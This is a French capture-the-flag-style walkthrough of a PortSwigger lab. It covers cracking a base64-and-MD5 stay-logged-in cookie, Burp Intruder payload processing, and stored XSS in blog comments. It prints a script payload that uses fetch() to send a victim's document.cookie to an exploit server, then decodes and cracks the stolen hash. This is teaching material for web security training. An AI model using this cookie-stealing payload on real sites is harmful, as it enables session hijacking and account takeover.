---
icon: key
---

# Cracking offline de mots de passe

### Offline password cracking

{% embed url="https://portswigger.net/web-security/authentication/other-mechanisms/lab-offline-password-cracking" %}

Ce laboratoire stocke un **hash de mot de passe dans un cookie**. De plus, la fonctionnalité de commentaires présente une **vulnérabilité XSS**.\
Objectif : récupérer le cookie _stay-logged-in_ de **carlos**, casser son mot de passe hors ligne, puis se connecter en tant que lui pour supprimer son compte.

**Identifiants fournis :**

* wiener : peter\
  **Victime :** carlos

<figure><img src="../../.gitbook/assets/{8D6D842C-F790-48A4-AC29-DCAC18AD2362}.png" alt=""><figcaption></figcaption></figure>

### 2. Fonctionnement du cookie _stay-logged-in_

Lorsque l’on coche _stay logged in_, la requête envoyée contient :

```bash
username=wiener&password=peter&stay-logged-in=on
```

Le serveur renvoie alors une cookie **stay-logged-in** encodée en **Base64** :

Décodage →

```bash
d2llbmVyOjUxZGMzMGRkYzQ3M2Q0M2E2MDExZTllYmJhNmNhNzcw
```

* wiener:51dc30ddc473d43a6011e9ebba6ca770

<figure><img src="../../.gitbook/assets/{6AB3A635-E199-44BF-B714-6ACE8E1B1173}.png" alt=""><figcaption></figcaption></figure>

On observe donc le schéma suivant :

<figure><img src="../../.gitbook/assets/{EF246861-71AC-4916-B27B-5B01FC1A0A9D}.png" alt=""><figcaption></figcaption></figure>

### 3. Tentative de craquage hors ligne via Intruder

Dans Burp, on peut créer un payload utilisant :

1. **Transformation MD5 du mot de passe**

<figure><img src="../../.gitbook/assets/{561FF24C-770D-42C2-A762-53BCF4E0A0C0}.png" alt="" width="548"><figcaption></figcaption></figure>

* **Préfixe “carlos:”**

<figure><img src="../../.gitbook/assets/{121E2E1E-D243-46BB-A5B6-6027CE044D09}.png" alt="" width="563"><figcaption></figcaption></figure>

1. **Encodage Base64 du tout**

<figure><img src="../../.gitbook/assets/{70A810DA-ECB0-4348-97E3-023F3348DD28}.png" alt="" width="563"><figcaption></figcaption></figure>

Puis tester un dictionnaire.

<figure><img src="../../.gitbook/assets/{010D57F5-A9E7-4888-8EAB-9910100A87FB}.png" alt=""><figcaption></figcaption></figure>

→ Aucun résultat concluant.

<figure><img src="../../.gitbook/assets/{4F7F1611-C9DC-43D1-9CA4-7B36022FA6EB}.png" alt=""><figcaption></figcaption></figure>

### 4. Exploitation du XSS dans les commentaires

Le champ commentaire est vulnérable à du JavaScript :

```javascript
<script>
   alert(0)
</script>
```

<figure><img src="../../.gitbook/assets/{8632D951-7016-48B0-B704-E2835E3AC592}.png" alt=""><figcaption></figcaption></figure>

On peut donc extraire les cookies via un _fetch_:

```javascript
<script>
   fetch("https://exploit-0a180072041825ef80c502b6013c00ef.exploit-server.net/exploit?cookie=" + btoa(document.cookie));
</script>
```

<figure><img src="../../.gitbook/assets/{83C329EE-DB34-4F02-B693-BB73FB37FAE5}.png" alt=""><figcaption></figcaption></figure>

La requête arrive bien sur notre exploit-server.

<figure><img src="../../.gitbook/assets/{DC8069FC-916A-4C9F-85E2-A762BA3C0895}.png" alt=""><figcaption></figcaption></figure>

### 5. Récupération et décodage du cookie de Carlos

Cookie intercepté (Base64) :

```bash
c2VjcmV0PXY2UE5LWnJ3czNYSmFNVWtaU09wOWJRbGRCVUVlQnhLOyBzdGF5LWxvZ2dlZC1pbj1ZMkZ5Ykc5ek9qSTJNekl6WXpFMlpEVm1OR1JoWW1abU0ySmlNVE0yWmpJME5qQmhPVFF6
```

Décodage →

* carlos:26323c16d5f4dabff3bb136f2460a943

<figure><img src="../../.gitbook/assets/{C77FC517-E8E7-49D0-9E4C-4014A6FADF02}.png" alt=""><figcaption></figcaption></figure>

### 6. Craquage du mot de passe

Après envoi du hash à CrackStation, il retourne :

{% embed url="https://crackstation.net/" %}

### 7. Finalisation

Connexion avec :

<figure><img src="../../.gitbook/assets/{C48D176E-0C1A-4449-BCEF-85FB87BFB2FF}.png" alt=""><figcaption></figcaption></figure>

**carlos : onceuponatime**

<figure><img src="../../.gitbook/assets/{D373E877-9B8A-4B15-BA6B-4EBE2C22EEFD}.png" alt=""><figcaption></figcaption></figure>
